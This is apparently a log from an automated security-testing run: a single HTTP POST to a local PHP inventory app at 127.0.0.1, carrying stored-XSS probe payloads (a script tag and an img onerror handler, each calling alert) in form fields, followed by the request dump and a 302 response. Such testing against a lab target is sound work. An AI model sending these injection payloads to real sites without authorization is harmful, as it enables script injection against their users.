# Tool Call Report: do_http_request

## Basic Info

- **Tool**: do_http_request
- **Task**: 1-5-1
- **Identifier**: sku_add_xss_test
- **Call ID**: 3EP9emNNmgzTTUriZpZHKpmYWdT

## Parameters

### Raw AI Response

(not available - preset params mode)

### Parsed Parameters (YAML)

``````````yaml
https: auto
method: POST
post-params: sku=xss_test&name=<script>alert(1)</script>&description=<img src=x onerror=alert(1)>
redirect-times: 0
show-request: "yes"
timeout: 10
url: http://127.0.0.1:8081/sku_add.php
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] mode: URL (POST http://127.0.0.1:8081/sku_add.php)
[info] request packet (361 bytes):
POST /sku_add.php HTTP/1.1
Host: 127.0.0.1:8081
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36
Content-Type: application/x-www-form-urlencoded
Content-Length: 110

sku=xss_test&name=%3Cscript%3Ealert%281%29%3C%2Fscript%3E&description=%3Cimg+src%3Dx+onerror%3Dalert%281%29%3E
[info] remote 127.0.0.1:8081 is open
[info] dns: 150ns, connect: 177.737µs, server: 4.287372ms, total: 4.644364ms
[info] response: HTTP/1.1 302 Found (body size: 0)
[info] request packet [size:361] saved to /home/djx/yakit-projects/temp/http-request-3146179015.txt
[info] response packet [size:202] saved to /home/djx/yakit-projects/temp/http-response-656937869.txt
[info] response packet (202 bytes):
HTTP/1.1 302 Found
Date: Fri, 29 May 2026 15:43:54 GMT
Server: Apache/2.4.56 (Debian)
X-Powered-By: PHP/8.0.30
Location: sku_system.php
Content-Type: text/html; charset=UTF-8
Content-Length: 0


``````````

## STDERR

(empty)
